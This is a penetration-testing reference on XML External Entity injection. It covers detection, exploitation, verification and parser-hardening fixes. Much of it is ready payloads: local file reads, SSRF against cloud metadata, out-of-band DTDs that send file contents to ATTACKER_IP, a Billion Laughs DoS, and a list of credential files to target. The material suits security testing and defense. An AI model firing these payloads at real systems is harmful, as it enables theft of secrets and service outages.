# XML External Entity (XXE) Injection Knowledge Base

## Overview

XML External Entity (XXE) injection is a vulnerability that exploits XML parsers that process external entity references. By defining and referencing malicious external entities, attackers can read local files, perform SSRF, exfiltrate data, or cause denial of service.

- **OWASP Classification**: A05:2021 - Security Misconfiguration (previously A04:2017 - XXE)
- **Common Targets**: XML/SOAP APIs, file upload (SVG, DOCX, XLSX), RSS/Atom feed parsers, SAML SSO implementations, XML-based configuration imports
- **Severity**: High (CVSS 7.5-9.0)
- **Impact**: File read, SSRF, data exfiltration, denial of service, in some cases RCE

## Detection Methods

### Manual Testing

1. **Entity expansion test**: Send XML with a simple entity definition and check if it resolves
2. **External entity test**: Reference an external resource (attacker-controlled server) and check for callback
3. **File read test**: Try reading `/etc/passwd` or `C:\Windows\win.ini`
4. **DTD loading test**: Reference an external DTD from attacker server

### Identifying XML Input Points

- SOAP API endpoints (Content-Type: text/xml)
- REST APIs accepting XML (Content-Type: application/xml)
- File uploads (SVG, DOCX, XLSX, XML configuration files)
- SAML SSO assertions
- RSS/Atom feed imports
- XML-RPC endpoints

### Automated Detection

```bash
# XXEinjector
ruby XXEinjector.rb --host=ATTACKER_IP --httpport=8080 --file=request.txt --path=/etc/passwd

# Nuclei XXE templates
nuclei -u "http://target.com" -t xxe/ -silent

# Using Burp Suite Collaborator for blind XXE detection
# Insert external entity referencing Burp Collaborator domain

# Manual with curl
curl -X POST "http://target.com/api" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
```

### Judgment Criteria

- File contents appear in XML response
- HTTP callback received at attacker server
- Error messages revealing file path or XML parser information
- Different response for valid vs invalid entity references
- Timeout when referencing non-existent external resources

## Exploitation Techniques

### Basic XXE - File Read

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

```xml
<!-- Windows file read -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root>&xxe;</root>
```

```xml
<!-- PHP source code read via filter -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
]>
<root>&xxe;</root>
```

### XXE - SSRF

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

```xml
<!-- Internal port scanning -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">
]>
<root>&xxe;</root>
```

### Blind XXE - Out-of-Band Data Exfiltration

```xml
<!-- Step 1: Send this XML to the target -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://ATTACKER_IP/evil.dtd">
  %xxe;
]>
<root>test</root>
```

```xml
<!-- Step 2: Host evil.dtd on attacker server -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER_IP/?data=%file;'>">
%eval;
%exfil;
```

```xml
<!-- Alternative: Using PHP filter for clean exfiltration -->
<!-- evil.dtd hosted on attacker: -->
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER_IP/?data=%file;'>">
%eval;
%exfil;
```

### Blind XXE - Error-Based Data Exfiltration

```xml
<!-- evil.dtd on attacker server -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;

<!-- The error message will contain file contents -->
```

### XXE via File Upload

```xml
<!-- SVG image with XXE -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text x="10" y="20">&xxe;</text>
</svg>
```

```xml
<!-- XLSX/DOCX: Modify [Content_Types].xml or other XML files inside the ZIP -->
<!-- 1. Unzip the DOCX/XLSX file -->
<!-- 2. Add XXE payload to one of the XML files -->
<!-- 3. Re-zip and upload -->

<!-- In [Content_Types].xml: -->
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE Types [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  &xxe;
</Types>
```

### XXE via SOAP

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getData>
      <input>&xxe;</input>
    </getData>
  </soap:Body>
</soap:Envelope>
```

### XXE via SAML

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                    ID="&xxe;"
                    Version="2.0">
</samlp:AuthnRequest>
```

### XInclude Attack (When You Cannot Control DOCTYPE)

```xml
<!-- When the application embeds user input into an existing XML document -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

### Billion Laughs (Denial of Service)

```xml
<!-- WARNING: DoS attack - use only with explicit authorization -->
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<root>&lol4;</root>
```

### Useful Files to Read

```
# Linux
/etc/passwd
/etc/shadow          (requires root)
/etc/hostname
/etc/hosts
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log
/home/USER/.ssh/id_rsa
/home/USER/.bash_history

# Windows
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\Users\USER\.ssh\id_rsa

# Application-specific
/var/www/html/.env
/var/www/html/config.php
/var/www/html/wp-config.php
/opt/app/application.properties
```

## Verification Methods

1. **Confirm file read**: Successfully read a known file (e.g., /etc/passwd)
2. **Confirm OOB callback**: Receive HTTP/DNS callback from target
3. **Demonstrate impact**: Show ability to read sensitive configuration files
4. **Evidence collection**:
   - HTTP request with XXE payload
   - HTTP response with extracted data
   - OOB callback server logs
   - Error messages containing file data

## Remediation Suggestions

### Quick Mitigations
- Disable external entity processing in XML parser configuration
- Disable DTD processing entirely if not needed
- Implement WAF rules blocking DOCTYPE declarations in XML input
- Validate and sanitize XML input before parsing

### Root Cause Fixes

```python
# Python - defusedxml
import defusedxml.ElementTree as ET
tree = ET.parse(xml_input)

# Python - lxml (disable entities)
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True)
```

```java
// Java - Disable DOCTYPE
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```

```php
// PHP - Disable entity loading
libxml_disable_entity_loader(true);
```

- Use JSON instead of XML where possible
- Keep XML parser libraries updated
- Implement strict schema validation for XML input
- Use less capable XML parsers that do not support entities
